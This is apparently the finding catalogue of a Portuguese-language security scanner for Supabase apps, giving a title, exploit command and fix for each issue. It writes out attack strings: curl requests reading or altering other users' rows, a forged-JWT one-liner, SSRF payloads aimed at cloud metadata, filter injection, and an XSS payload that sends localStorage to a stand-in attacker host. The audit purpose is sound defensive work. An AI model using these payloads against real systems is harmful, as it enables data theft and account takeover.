// Para cada tipo de achado: título, exploit reproduzível e correção sugerida.
// Exploits usam só leitura (GET) ou SQL dentro de transação com ROLLBACK.
// Variáveis: $SUPABASE_URL, $ANON_KEY (pública), $JWT_A (token de um usuário de teste), $DATABASE_URL.

const q = (s) => `"${s}"`;
const tab = (f) => `${f.schema || 'public'}.${f.tabela}`;
const sqlComoAnon = (corpo) => `begin;\n  set local role anon;\n  select set_config('request.jwt.claims', '{"role":"anon"}', true);\n  ${corpo}\nrollback;`;
const sqlComoUsuario = (uid, corpo) => `begin;\n  set local role authenticated;\n  select set_config('request.jwt.claims', '{"sub":"${uid || '<uuid-do-usuario-A>'}","role":"authenticated"}', true);\n  ${corpo}\nrollback;`;
const nomePolicy = (f) => (f.objeto.split(' :: ')[1] || '<policy>');
const rest = (f) => `curl -s "$SUPABASE_URL/rest/v1/${f.tabela}?select=*&limit=5" \\\n  -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY"`;

export const CATALOGO = {
  tabela_sem_rls: {
    titulo: (f) => `Tabela ${tab(f)} sem RLS, aberta pela API`, owasp: 'A01',
    exploit: (f) => `${rest(f)}\n# devolve as linhas. Escrita também passa se anon tiver INSERT/UPDATE/DELETE.\n# No banco:\n${sqlComoAnon(`select count(*) from ${tab(f)};`)}`,
    correcao: (f) => `alter table ${tab(f)} enable row level security;\n-- crie as policies mínimas (ex.: dono da linha):\ncreate policy "dono lê" on ${tab(f)} for select to authenticated using (user_id = (select auth.uid()));\n-- se a tabela não deve ir para a API:\nrevoke all on ${tab(f)} from anon, authenticated;`,
  },
  policy_com_rls_desligado: {
    titulo: (f) => `Policies escritas em ${tab(f)}, mas RLS desligado`, owasp: 'A01',
    exploit: (f) => rest(f), correcao: (f) => `alter table ${tab(f)} enable row level security;`,
  },
  rls_sem_policy: {
    titulo: (f) => `RLS ligado sem policy em ${tab(f)} (nega tudo)`, owasp: '-',
    exploit: () => 'Não é brecha: nenhum usuário da API lê/escreve. Confirme se é intencional.',
    correcao: (f) => `-- se a tabela é só de backend, revogue a API: revoke all on ${tab(f)} from anon, authenticated;`,
  },
  policy_true_anon: {
    titulo: (f) => `Policy ${q(nomePolicy(f))} libera ${tab(f)} para qualquer pessoa`, owasp: 'A01',
    exploit: (f) => `${rest(f)}\n${sqlComoAnon(`select * from ${tab(f)} limit 5;`)}`,
    correcao: (f) => `drop policy if exists ${q(nomePolicy(f))} on ${tab(f)};\ncreate policy ${q(nomePolicy(f))} on ${tab(f)} for select to authenticated\n  using (user_id = (select auth.uid()));  -- ou o filtro de tenant correto`,
  },
  policy_true_authenticated: {
    titulo: (f) => `Qualquer usuário logado altera qualquer linha de ${tab(f)}`, owasp: 'A01',
    exploit: (f) => `curl -s -X PATCH "$SUPABASE_URL/rest/v1/${f.tabela}?id=eq.<id-de-outro-usuario>" \\\n  -H "apikey: $ANON_KEY" -H "Authorization: Bearer $JWT_A" -H "Content-Type: application/json" -d '{"<coluna>":"x"}'\n# Em homologação, prove no banco sem gravar:\n${sqlComoUsuario(null, `update ${tab(f)} set <coluna> = <coluna> where <dono> <> auth.uid() returning *;`)}`,
    correcao: (f) => `drop policy if exists ${q(nomePolicy(f))} on ${tab(f)};\ncreate policy ${q(nomePolicy(f))} on ${tab(f)} for update to authenticated\n  using (user_id = (select auth.uid())) with check (user_id = (select auth.uid()));`,
  },
  check_true: {
    titulo: (f) => `WITH CHECK (true) em ${tab(f)}: o usuário grava qualquer dono/tenant`, owasp: 'A01',
    exploit: (f) => `curl -s -X PATCH "$SUPABASE_URL/rest/v1/${f.tabela}?id=eq.<id-da-minha-linha>" -H "apikey: $ANON_KEY" \\\n  -H "Authorization: Bearer $JWT_A" -H "Content-Type: application/json" -d '{"user_id":"<uuid-da-vitima>"}'`,
    correcao: (f) => `alter policy ${q(nomePolicy(f))} on ${tab(f)} with check (user_id = (select auth.uid()));`,
  },
  insert_sem_dono: {
    titulo: (f) => `INSERT em ${tab(f)} não amarra o dono`, owasp: 'A01',
    exploit: (f) => `curl -s -X POST "$SUPABASE_URL/rest/v1/${f.tabela}" -H "apikey: $ANON_KEY" -H "Authorization: Bearer $JWT_A" \\\n  -H "Content-Type: application/json" -d '{"user_id":"<uuid-da-vitima>", "...":"..."}'`,
    correcao: (f) => `alter policy ${q(nomePolicy(f))} on ${tab(f)} with check (user_id = (select auth.uid()));`,
  },
  policy_user_metadata: {
    titulo: (f) => `Policy de ${tab(f)} confia em user_metadata (editável pelo usuário)`, owasp: 'A01',
    exploit: () => `// no console do navegador, logado como usuário comum:\nawait supabase.auth.updateUser({ data: { role: 'admin' } });\nawait supabase.auth.refreshSession();\n// agora as policies que leem user_metadata tratam você como admin`,
    correcao: (f) => `-- use app_metadata (só o servidor altera) ou uma tabela de papéis com função security definer:\nalter policy ${q(nomePolicy(f))} on ${tab(f)} using ((auth.jwt() -> 'app_metadata' ->> 'role') = 'admin');`,
  },
  escalada_coluna_poder: {
    titulo: (f) => `Escalada de privilégio: usuário altera ${f.coluna} em ${tab(f)}`, owasp: 'A01',
    exploit: (f) => `curl -s -X PATCH "$SUPABASE_URL/rest/v1/${f.tabela}?id=eq.<meu-uuid>" -H "apikey: $ANON_KEY" \\\n  -H "Authorization: Bearer $JWT_A" -H "Content-Type: application/json" -d '{"${f.coluna}": true}'\n# homologação, sem gravar:\n${sqlComoUsuario(null, `update ${tab(f)} set ${f.coluna} = ${f.coluna} where id = auth.uid() returning id;  -- 1 linha = aceito`)}`,
    correcao: (f) => `-- tire o privilégio de coluna e conceda só as colunas editáveis:\nrevoke update on ${tab(f)} from authenticated;\ngrant update (nome /* , demais colunas editáveis */) on ${tab(f)} to authenticated;\n-- melhor ainda: mova "${f.coluna}" para uma tabela de papéis que só o backend escreve.`,
  },
  escalada_tabela_papeis: {
    titulo: (f) => `Escalada: usuário se insere como admin/membro em ${tab(f)}`, owasp: 'A01',
    exploit: (f) => `curl -s -X POST "$SUPABASE_URL/rest/v1/${f.tabela}" -H "apikey: $ANON_KEY" -H "Authorization: Bearer $JWT_A" \\\n  -H "Content-Type: application/json" -d '{"user_id":"<meu-uuid>","org_id":"<org-de-outro-cliente>","role":"owner"}'\n${sqlComoUsuario(null, `insert into ${tab(f)} (user_id, org_id, role) values (auth.uid(), '<org-alheia>', 'owner') returning *;`)}`,
    correcao: (f) => `drop policy if exists ${q(nomePolicy(f))} on ${tab(f)};\n-- entrada em org só por convite/edge function com service role, ou:\ncreate policy "admin da org adiciona" on ${tab(f)} for insert to authenticated\n  with check (public.is_org_admin(org_id));  -- função security definer com search_path fixo`,
  },
  tenant_nao_filtrado: {
    titulo: (f) => `Isolamento: policy de ${tab(f)} não filtra ${f.coluna}`, owasp: 'A01',
    exploit: (f) => `curl -s "$SUPABASE_URL/rest/v1/${f.tabela}?select=${f.coluna},*&limit=20" -H "apikey: $ANON_KEY" -H "Authorization: Bearer $JWT_A"\n# aparecem linhas de outros ${f.coluna}\n${sqlComoUsuario(null, `select ${f.coluna}, count(*) from ${tab(f)} group by 1;`)}`,
    correcao: (f) => `drop policy if exists ${q(nomePolicy(f))} on ${tab(f)};\ncreate policy ${q(nomePolicy(f))} on ${tab(f)} for select to authenticated\n  using (${f.coluna} in (select org_id from public.members where user_id = (select auth.uid())));`,
  },
  vazamento_entre_tenants: {
    titulo: (f) => `PROVADO: um cliente lê dados de outro em ${tab(f)}`, owasp: 'A01',
    exploit: (f) => `${sqlComoUsuario(f.usuarioA, `select ${f.coluna}, count(*) from ${tab(f)} group by 1;  -- mais de um ${f.coluna}`)}\n# pela API, com o token do usuário A:\ncurl -s "$SUPABASE_URL/rest/v1/${f.tabela}?select=${f.coluna}&limit=50" -H "apikey: $ANON_KEY" -H "Authorization: Bearer $JWT_A"`,
    correcao: (f) => `-- toda policy de ${tab(f)} precisa filtrar pelo tenant do usuário:\ncreate or replace function public.minhas_orgs() returns setof uuid language sql stable security definer set search_path = '' as $$\n  select org_id from public.members where user_id = (select auth.uid()) $$;\nrevoke execute on function public.minhas_orgs() from public, anon;\n-- e em cada policy: using (${f.coluna} in (select public.minhas_orgs()))`,
  },
  le_dado_de_outro_usuario: {
    titulo: (f) => `PROVADO: usuário lê linhas de outro usuário em ${tab(f)}`, owasp: 'A01',
    exploit: (f) => sqlComoUsuario(f.usuarioA, `select count(*) from ${tab(f)} where ${f.coluna}::text = '${f.usuarioB || '<uuid-do-usuario-B>'}';`),
    correcao: (f) => `-- se não for intencional:\ncreate policy "só o dono" on ${tab(f)} for select to authenticated using (${f.coluna} = (select auth.uid()));\n-- e remova a policy permissiva atual.`,
  },
  anon_le_dados: {
    titulo: (f) => `PROVADO: sem login, a anon key lê ${tab(f)}`, owasp: 'A01',
    exploit: (f) => `${rest(f)}\n${sqlComoAnon(`select * from ${tab(f)} limit 5;`)}`,
    correcao: (f) => `-- se não é conteúdo público:\nrevoke select on ${tab(f)} from anon;\n-- e/ou troque a policy por uma que exija login e dono/tenant.\n-- se é público de propósito, liste em VARREDURA_TABELAS_PUBLICAS.`,
  },
  rest_anon_confirmado: {
    titulo: (f) => `PROVADO pela internet: /rest/v1/${f.tabela} entrega dados com a anon key`, owasp: 'A01',
    exploit: (f) => rest(f), correcao: (f) => `revoke select on public.${f.tabela} from anon;  -- ou policy correta`,
  },
  security_definer_exposta: {
    titulo: (f) => `Função SECURITY DEFINER ${f.funcao} chamável pela API`, owasp: 'A01',
    exploit: (f) => `curl -s -X POST "$SUPABASE_URL/rest/v1/rpc/${f.funcao}" -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY" \\\n  -H "Content-Type: application/json" -d '{}'`,
    correcao: (f) => `revoke execute on function ${f.objeto} from public, anon;\n-- se precisa ser pública: confira auth.uid() no corpo e fixe o search_path:\nalter function ${f.objeto} set search_path = '';\n-- antes de revogar: grep -rn "rpc('${f.funcao}'" src/  (a tela chama antes do login?)`,
  },
  sql_dinamico_exposto: {
    titulo: (f) => `SQL arbitrário via RPC ${f.funcao}`, owasp: 'A03',
    exploit: (f) => `curl -s -X POST "$SUPABASE_URL/rest/v1/rpc/${f.funcao}" -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY" \\\n  -H "Content-Type: application/json" -d '{"q":"select 1"}'   # troque por qualquer SQL`,
    correcao: (f) => `drop function if exists ${f.objeto};\n-- nunca exponha EXECUTE de texto vindo do cliente. Faça funções específicas, com parâmetros tipados.`,
  },
  funcao_sem_search_path: {
    titulo: (f) => `Função ${f.funcao} sem search_path fixo`, owasp: 'A05',
    exploit: () => 'Quem consegue criar objeto em um schema do search_path cria uma função/tabela homônima que a função executa com os privilégios do dono.',
    correcao: (f) => `alter function ${f.objeto} set search_path = '';  -- e qualifique os nomes (public.tabela)`,
  },
  view_fura_rls: {
    titulo: (f) => `View ${tab(f)} ignora o RLS (sem security_invoker)`, owasp: 'A01',
    exploit: (f) => `${rest(f)}\n# a view devolve linhas que o RLS da tabela de baixo esconderia`,
    correcao: (f) => `alter view ${tab(f)} set (security_invoker = true);`,
  },
  matview_exposta: {
    titulo: (f) => `Materialized view ${tab(f)} exposta (sem RLS)`, owasp: 'A01',
    exploit: (f) => rest(f), correcao: (f) => `revoke select on ${tab(f)} from anon, authenticated;  -- ou mova para schema não exposto`,
  },
  foreign_table_exposta: {
    titulo: (f) => `Foreign table ${tab(f)} exposta`, owasp: 'A01',
    exploit: (f) => rest(f), correcao: (f) => `revoke all on ${tab(f)} from anon, authenticated;`,
  },
  auth_users_exposto: {
    titulo: (f) => `${tab(f)} expõe auth.users pela API`, owasp: 'A01',
    exploit: (f) => rest(f),
    correcao: (f) => `revoke select on ${tab(f)} from anon, authenticated;\n-- ou: alter view ${tab(f)} set (security_invoker = true); e use uma tabela public.profiles com RLS`,
  },
  coluna_sensivel: {
    titulo: (f) => `Coluna sensível ${f.coluna} legível em ${tab(f)}`, owasp: 'A02',
    exploit: (f) => `curl -s "$SUPABASE_URL/rest/v1/${f.tabela}?select=${f.coluna}&limit=5" -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY"`,
    correcao: (f) => `revoke select (${f.coluna}) on ${tab(f)} from anon, authenticated;\n-- ou: revoke select on ${tab(f)} from anon, authenticated; grant select (id, /* colunas públicas */) on ${tab(f)} to authenticated;\n-- segredo de integração: guarde no Vault (vault.create_secret) e leia só em edge function.`,
  },
  bucket_publico: {
    titulo: (f) => `Bucket público: ${f.tabela}`, owasp: 'A01',
    exploit: (f) => `curl -sI "$SUPABASE_URL/storage/v1/object/public/${f.tabela}/<caminho-do-arquivo>"   # 200 sem login`,
    correcao: (f) => `update storage.buckets set public = false where id = '${f.tabela}';\n-- e sirva arquivos com createSignedUrl() (link que expira).`,
  },
  storage_policy_frouxa: {
    titulo: (f) => `Storage: policy ${q(nomePolicy(f))} não amarra o dono`, owasp: 'A01',
    exploit: () => `// logado como usuário A, sobrescreva/apague arquivo de outro usuário:\nawait supabase.storage.from('<bucket>').upload('<pasta-do-usuario-B>/arquivo.pdf', file, { upsert: true })`,
    correcao: (f) => `drop policy if exists ${q(nomePolicy(f))} on storage.objects;\ncreate policy ${q(nomePolicy(f))} on storage.objects for insert to authenticated\n  with check (bucket_id = '<bucket>' and (storage.foldername(name))[1] = (select auth.uid())::text);`,
  },
  storage_listagem_aberta: {
    titulo: (f) => `Storage: qualquer um lista arquivos (${nomePolicy(f)})`, owasp: 'A01',
    exploit: () => `curl -s -X POST "$SUPABASE_URL/storage/v1/object/list/<bucket>" -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY" \\\n  -H "Content-Type: application/json" -d '{"prefix":""}'`,
    correcao: (f) => `drop policy if exists ${q(nomePolicy(f))} on storage.objects;  -- bucket público não precisa de policy de SELECT para servir arquivos`,
  },
  extensao_em_public: {
    titulo: (f) => `Extensão ${f.objeto} no schema public`, owasp: 'A05',
    exploit: () => 'As funções da extensão aparecem em /rest/v1/rpc/.',
    correcao: (f) => `alter extension "${f.objeto}" set schema extensions;`,
  },
  funcao_rede_exposta: {
    titulo: (f) => `SSRF: ${f.funcao} chamável pela API`, owasp: 'A10',
    exploit: (f) => `curl -s -X POST "$SUPABASE_URL/rest/v1/rpc/${f.funcao}" -H "apikey: $ANON_KEY" -H "Content-Type: application/json" \\\n  -d '{"url":"http://169.254.169.254/latest/meta-data/"}'`,
    correcao: (f) => `revoke execute on function ${f.objeto} from public, anon, authenticated;`,
  },
  default_privilege_anon: {
    titulo: () => 'Toda tabela nova nasce com acesso para anon', owasp: 'A05',
    exploit: () => 'Tabela criada sem "enable row level security" fica aberta pela API no mesmo segundo.',
    correcao: () => `-- opcional (endurecimento): tabelas novas sem grant automático para anon\nalter default privileges in schema public revoke all on tables from anon;\n-- e conceda explicitamente onde fizer sentido.`,
  },
  realtime_exposto: {
    titulo: (f) => `Realtime transmite ${tab(f)} para anon`, owasp: 'A01',
    exploit: (f) => `// no console de qualquer site:\nsupabase.channel('x').on('postgres_changes', { event: '*', schema: '${f.schema}', table: '${f.tabela}' }, console.log).subscribe()`,
    correcao: (f) => `alter publication supabase_realtime drop table ${tab(f)};  -- ou corrija o RLS (o Realtime respeita RLS)`,
  },
  policy_auth_role: {
    titulo: (f) => `Policy de ${tab(f)} usa auth.role()`, owasp: 'A01',
    exploit: () => 'Com login anônimo ligado, o anônimo também passa no auth.role() = \'authenticated\'.',
    correcao: (f) => `-- troque por: create policy ... to authenticated using (user_id = (select auth.uid()))`,
  },
  fila_pgmq_exposta: {
    titulo: (f) => `Fila ${tab(f)} exposta sem RLS`, owasp: 'A01',
    exploit: () => `curl -s -X POST "$SUPABASE_URL/rest/v1/rpc/read" -H "apikey: $ANON_KEY" -H "Content-Profile: pgmq_public" -d '{"queue_name":"<fila>","sleep_seconds":0,"n":10}'`,
    correcao: (f) => `alter table ${tab(f)} enable row level security;`,
  },
  sem_usuarios_teste: { titulo: () => 'Prova de isolamento entre clientes não rodou', owasp: '-', exploit: () => '-', correcao: () => 'Crie 2 usuários de teste em clientes diferentes e defina VARREDURA_USUARIO_TESTE_A/B no .varredura.env.' },

  // edge functions / auth
  edge_aberta: {
    titulo: (f) => `Edge function ${f.funcao} aberta para qualquer um`, owasp: 'A01/A07',
    exploit: (f) => `curl -s -X POST "$SUPABASE_URL/functions/v1/${f.funcao}" -H "Content-Type: application/json" -d '{}'   # sem token nenhum`,
    correcao: (f) => `# supabase/config.toml\n[functions.${f.funcao}]\nverify_jwt = true\n# e no código: const { data: { user } } = await supabase.auth.getUser(req.headers.get('Authorization')!.replace('Bearer ', ''))\n# se for webhook: valide a assinatura HMAC do provedor.`,
  },
  webhook_sem_hmac: {
    titulo: (f) => `Webhook ${f.funcao} sem verificação de assinatura`, owasp: 'A08',
    exploit: (f) => `curl -s -X POST "$SUPABASE_URL/functions/v1/${f.funcao}" -H "Content-Type: application/json" \\\n  -d '{"type":"payment.approved","data":{"id":"forjado"}}'   # evento falso aceito`,
    correcao: () => `// Deno: valide o HMAC do corpo CRU antes de qualquer coisa\nconst corpo = await req.text();\nconst chave = await crypto.subtle.importKey('raw', new TextEncoder().encode(Deno.env.get('WEBHOOK_SECRET')!), { name: 'HMAC', hash: 'SHA-256' }, false, ['verify']);\nconst assinatura = hexParaBytes(req.headers.get('x-signature') ?? '');\nconst ok = await crypto.subtle.verify('HMAC', chave, assinatura, new TextEncoder().encode(corpo));\nif (!ok) return new Response('assinatura inválida', { status: 401 });\n// Stripe: stripe.webhooks.constructEventAsync(corpo, sig, segredo). Recuse timestamp com mais de 5 min (replay).`,
  },
  edge_sem_jwt_sem_codigo: {
    titulo: (f) => `Edge function ${f.funcao} publicada sem JWT e sem código no repo`, owasp: 'A01',
    exploit: (f) => `curl -s -X POST "$SUPABASE_URL/functions/v1/${f.funcao}" -d '{}'`,
    correcao: () => 'Traga o código para o repositório (supabase functions download <nome>) e confira a autenticação.',
  },
  claims_sem_verificar: {
    titulo: (f) => `Edge function ${f.funcao} lê o JWT sem validar a assinatura`, owasp: 'A07',
    exploit: (f) => `# monte um JWT com qualquer "sub"/"role" e assinatura falsa:\nTOKEN="$(printf '{"alg":"HS256"}' | base64 | tr -d '=').$(printf '{"sub":"<uuid-da-vitima>","role":"authenticated"}' | base64 | tr -d '=').x"\ncurl -s -X POST "$SUPABASE_URL/functions/v1/${f.funcao}" -H "Authorization: Bearer $TOKEN" -d '{}'`,
    correcao: () => `// valide: const { data, error } = await supabase.auth.getClaims(token)  (ou getUser(token)), e use data.claims.sub`,
  },
  edge_idor: {
    titulo: (f) => `IDOR na edge function ${f.funcao} (identidade vem do corpo)`, owasp: 'A01',
    exploit: (f) => `curl -s -X POST "$SUPABASE_URL/functions/v1/${f.funcao}" -H "Authorization: Bearer $JWT_A" \\\n  -H "Content-Type: application/json" -d '{"user_id":"<uuid-da-vitima>"}'`,
    correcao: () => `// nunca confie em user_id/org_id do corpo com service role:\nconst { data: { user } } = await supabase.auth.getUser(token);\nconst userId = user.id;  // e confira o pertencimento à org antes de agir`,
  },
  hmac_comparacao_fraca: {
    titulo: (f) => `Comparação de assinatura vulnerável a tempo em ${f.funcao}`, owasp: 'A02',
    exploit: () => 'Ataque de tempo: mede a resposta byte a byte até acertar a assinatura (difícil, mas possível na mesma região).',
    correcao: () => `// use crypto.subtle.verify (tempo constante) em vez de comparar strings com ===`,
  },
  cors_credenciais: {
    titulo: (f) => `CORS aberto com credenciais em ${f.funcao || f.objeto}`, owasp: 'A05',
    exploit: (f) => `curl -si -X OPTIONS "$SUPABASE_URL/functions/v1/${f.funcao}" -H "Origin: https://site-atacante.example" -H "Access-Control-Request-Method: POST"`,
    correcao: () => `const permitidas = ['https://seuapp.com'];\nconst origem = req.headers.get('origin') ?? '';\nconst cors = { 'Access-Control-Allow-Origin': permitidas.includes(origem) ? origem : permitidas[0], 'Vary': 'Origin' };`,
  },
  edge_ssrf: {
    titulo: (f) => `SSRF na edge function ${f.funcao}`, owasp: 'A10',
    exploit: (f) => `curl -s -X POST "$SUPABASE_URL/functions/v1/${f.funcao}" -H "Authorization: Bearer $JWT_A" -d '{"url":"http://169.254.169.254/"}'`,
    correcao: () => '// aceite só hosts de uma lista fixa; recuse IP privado, localhost e esquemas diferentes de https.',
  },
  edge_injecao: {
    titulo: (f) => `Injeção em filtro/consulta na edge function ${f.funcao}`, owasp: 'A03',
    exploit: () => `# envie no campo usado no filtro: ",user_id.neq.00000000-0000-0000-0000-000000000000"`,
    correcao: () => '// use .eq(coluna, valor) / parâmetros tipados; nunca monte .or()/SQL com template string de entrada.',
  },
  auth_autoconfirm: { titulo: () => 'Cadastro sem confirmação de e-mail', owasp: 'A07', exploit: () => 'Crie conta com o e-mail de outra pessoa; se o app associa dados por e-mail, você herda o acesso.', correcao: () => 'Supabase > Authentication > Providers > Email: ligue "Confirm email".' },
  auth_anonimo: { titulo: () => 'Login anônimo ligado', owasp: 'A07', exploit: () => `const { data } = await supabase.auth.signInAnonymously(); // vira "authenticated"`, correcao: () => 'Desligue se não usa, ou adicione (auth.jwt()->>\'is_anonymous\')::boolean is false nas policies.' },
  auth_redirect_curinga: { titulo: () => 'Redirect de login com curinga amplo', owasp: 'A01', exploit: () => 'Atacante publica um preview em *.vercel.app e recebe o token do magic link/OAuth da vítima.', correcao: () => 'Authentication > URL Configuration: liste só os domínios exatos (https://seuapp.com/**).' },
  auth_senha_curta: { titulo: () => 'Senha mínima curta', owasp: 'A07', exploit: () => 'Força bruta/credential stuffing.', correcao: () => 'Authentication > Providers > Email: mínimo 8+ e exigir variedade.' },
  auth_senha_vazada: { titulo: () => 'Proteção de senha vazada desligada', owasp: 'A07', exploit: () => 'Usuário entra com senha que já vazou em outro site.', correcao: () => 'Authentication > Attack Protection: ligue "Leaked password protection".' },
  auth_sem_captcha: { titulo: () => 'Cadastro aberto sem captcha', owasp: 'A07', exploit: () => 'Robô cria milhares de contas.', correcao: () => 'Authentication > Attack Protection: ligue captcha (Turnstile/hCaptcha).' },
  auth_jwt_longo: { titulo: () => 'JWT com validade longa', owasp: 'A07', exploit: () => 'Token roubado vale por muito tempo.', correcao: () => 'JWT expiry ≤ 3600s.' },

  // segredos
  segredo_no_repo: {
    titulo: (f) => `Segredo no repositório: ${f.objeto.split(' :: ')[0]}`, owasp: 'A02',
    exploit: (f) => `git grep -n "${(f.detalhe.match(/: (\S{6})/) || [])[1] || ''}"   # qualquer um com acesso ao repo usa a chave`,
    correcao: () => '1) ROTACIONE a chave no painel do provedor (apagar do código não basta).\n2) Mova para variável de ambiente do servidor/edge function (supabase secrets set NOME=...).\n3) Limpe o histórico (git filter-repo) se o repo for ou já foi público.',
  },
  segredo_no_bundle: {
    titulo: (f) => `Segredo no JavaScript publicado: ${f.objeto.split(' :: ')[1]}`, owasp: 'A02',
    exploit: (f) => `curl -s "$APP_URL${f.arquivo?.startsWith('/') ? f.arquivo : ''}" | grep -o "<início-da-chave>[^\\"']*"`,
    correcao: () => '1) ROTACIONE a chave agora.\n2) Tire do front: a chamada que usa essa chave vai para uma edge function.\n3) Nada com prefixo VITE_/NEXT_PUBLIC_ pode ser segredo.',
  },
  segredo_em_variavel_publica: {
    titulo: (f) => `Variável pública com nome de segredo: ${f.objeto.split(' :: ')[1]}`, owasp: 'A02',
    exploit: () => 'Abra o site, DevTools > Sources, procure o nome/valor: está no bundle.',
    correcao: () => 'Renomeie sem o prefixo público, mova o uso para edge function e rotacione o valor.',
  },
  segredo_no_historico: {
    titulo: (f) => `Segredo no histórico do git: ${f.objeto.split(' :: ')[0]}`, owasp: 'A02',
    exploit: (f) => `git show ${(f.objeto.match(/@ (\w+)/) || [])[1] || '<commit>'} | head -50`,
    correcao: () => 'Rotacione a chave. Depois, se quiser limpar: git filter-repo --replace-text (e force push combinado com o time).',
  },
  env_versionado: {
    titulo: (f) => `Arquivo ${f.objeto} versionado com segredos`, owasp: 'A02',
    exploit: (f) => `git show HEAD:${f.objeto}`,
    correcao: (f) => `git rm --cached ${f.objeto} && echo "${f.objeto}" >> .gitignore\n# e rotacione as chaves privadas que estavam nele.\n# ATENÇÃO (Lovable): o build do Lovable lê o .env do repo; mantenha nele só as VITE_ públicas.`,
  },
  bundle_inacessivel: { titulo: () => 'Bundle publicado não foi varrido', owasp: '-', exploit: () => '-', correcao: () => 'Confira APP_URL.' },

  // web
  sem_csp: {
    titulo: () => 'Site sem Content-Security-Policy', owasp: 'A05',
    exploit: (f) => `curl -sI "${f.objeto.startsWith('http') ? f.objeto : 'https://' + f.objeto}" | grep -i content-security-policy   # vazio`,
    correcao: () => `// vercel.json\n{\n  "headers": [{ "source": "/(.*)", "headers": [\n    { "key": "Content-Security-Policy", "value": "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline' https://fonts.googleapis.com; font-src 'self' https://fonts.gstatic.com; img-src 'self' data: blob: https:; connect-src 'self' https://<ref>.supabase.co wss://<ref>.supabase.co; frame-ancestors 'none'; base-uri 'self'; object-src 'none'; form-action 'self'" },\n    { "key": "Strict-Transport-Security", "value": "max-age=63072000; includeSubDomains; preload" },\n    { "key": "X-Content-Type-Options", "value": "nosniff" },\n    { "key": "X-Frame-Options", "value": "DENY" },\n    { "key": "Referrer-Policy", "value": "strict-origin-when-cross-origin" },\n    { "key": "Permissions-Policy", "value": "camera=(), microphone=(), geolocation=()" }\n  ]}]\n}\n// publique primeiro como Content-Security-Policy-Report-Only para não quebrar nada.`,
  },
  csp_fraca: { titulo: (f) => `CSP fraca: ${f.detalhe.slice(0, 60)}`, owasp: 'A05', exploit: () => 'Um XSS continua rodando apesar da CSP.', correcao: () => "Remova 'unsafe-inline'/'unsafe-eval' de script-src (use nonce/hash) e restrinja origens." },
  sem_hsts: { titulo: () => 'Sem HSTS', owasp: 'A02', exploit: () => 'Rede hostil (Wi-Fi público) rebaixa o primeiro acesso para HTTP.', correcao: () => 'Header Strict-Transport-Security: max-age=63072000; includeSubDomains; preload' },
  hsts_curto: { titulo: () => 'HSTS curto', owasp: 'A02', exploit: () => '-', correcao: () => 'max-age=63072000' },
  sem_antiframe: { titulo: () => 'Site pode ser embutido em iframe (clickjacking)', owasp: 'A05', exploit: () => `<iframe src="$APP_URL" style="opacity:0.01"></iframe>  <!-- num site do atacante -->`, correcao: () => "Header X-Frame-Options: DENY e/ou CSP frame-ancestors 'none'." },
  sem_nosniff: { titulo: () => 'Sem X-Content-Type-Options', owasp: 'A05', exploit: () => '-', correcao: () => 'X-Content-Type-Options: nosniff' },
  sem_referrer_policy: { titulo: () => 'Sem Referrer-Policy', owasp: 'A05', exploit: () => '-', correcao: () => 'Referrer-Policy: strict-origin-when-cross-origin' },
  sem_permissions_policy: { titulo: () => 'Sem Permissions-Policy', owasp: 'A05', exploit: () => '-', correcao: () => 'Permissions-Policy: camera=(), microphone=(), geolocation=()' },
  vercel_sem_csp: { titulo: () => 'vercel.json sem CSP', owasp: 'A05', exploit: () => '-', correcao: () => 'Veja a correção de "Site sem Content-Security-Policy".' },
  vercel_sem_antiframe: { titulo: () => 'vercel.json sem proteção contra iframe', owasp: 'A05', exploit: () => '-', correcao: () => "X-Frame-Options: DENY ou frame-ancestors 'none'." },
  cors_app: { titulo: () => 'CORS * com credenciais no site', owasp: 'A05', exploit: () => '-', correcao: () => 'Liste as origens permitidas.' },
  openapi_exposto: { titulo: () => 'Mapa da API exposto em /rest/v1/', owasp: 'A05', exploit: () => `curl -s "$SUPABASE_URL/rest/v1/" -H "apikey: $ANON_KEY" | head`, correcao: () => 'Normal no Supabase. Reduza a superfície: tabelas internas em schema não exposto e revoke de anon onde não precisa.' },

  // deps
  dependencia_vulneravel: {
    titulo: (f) => `Dependência vulnerável: ${f.pacote}`, owasp: 'A06',
    exploit: (f) => `npm audit --omit=dev | grep -A5 "${f.pacote}"   # detalhes e prova de conceito nos links do advisory`,
    correcao: (f) => `npm install ${f.pacote}@latest   # ou npm audit fix; teste o build antes de publicar`,
  },
  sem_lockfile: { titulo: () => 'Sem lockfile', owasp: 'A08', exploit: () => '-', correcao: () => 'npm install && git add package-lock.json' },

  // front
  xss_dangerously: { titulo: (f) => `XSS: dangerouslySetInnerHTML em ${f.arquivo}`, owasp: 'A03', exploit: () => `Grave no campo que alimenta esse HTML: <img src=x onerror="fetch('https://atacante.example/?s='+btoa(JSON.stringify(localStorage)))">`, correcao: () => `import DOMPurify from 'dompurify';\n<div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(html) }} />` },
  xss_innerhtml: { titulo: (f) => `XSS: HTML cru no DOM em ${f.arquivo}`, owasp: 'A03', exploit: () => '<img src=x onerror=alert(document.domain)>', correcao: () => 'Use textContent ou DOMPurify.sanitize.' },
  markdown_html_cru: { titulo: (f) => `Markdown com HTML cru em ${f.arquivo}`, owasp: 'A03', exploit: () => '<script>/<img onerror> dentro do markdown', correcao: () => 'Adicione rehype-sanitize ou remova rehype-raw.' },
  eval: { titulo: (f) => `eval/new Function em ${f.arquivo}`, owasp: 'A03', exploit: () => 'Entrada controlada vira código.', correcao: () => 'Remova eval; use JSON.parse/mapas de funções.' },
  postgrest_injecao_filtro: { titulo: (f) => `Injeção em filtro PostgREST em ${f.arquivo}`, owasp: 'A03', exploit: () => 'Digite no campo de busca: x,user_id.neq.00000000-0000-0000-0000-000000000000', correcao: () => `// escape a entrada ou use .ilike('coluna', \`%\${termo}%\`) / .eq(); nunca .or(\`...\${entrada}\`)` },
  redirect_aberto: { titulo: (f) => `Redirect aberto em ${f.arquivo}`, owasp: 'A01', exploit: () => '$APP_URL/login?redirect=https://site-falso.example', correcao: () => `const destino = params.get('redirect') ?? '/';\nif (!destino.startsWith('/') || destino.startsWith('//')) return navigate('/');` },
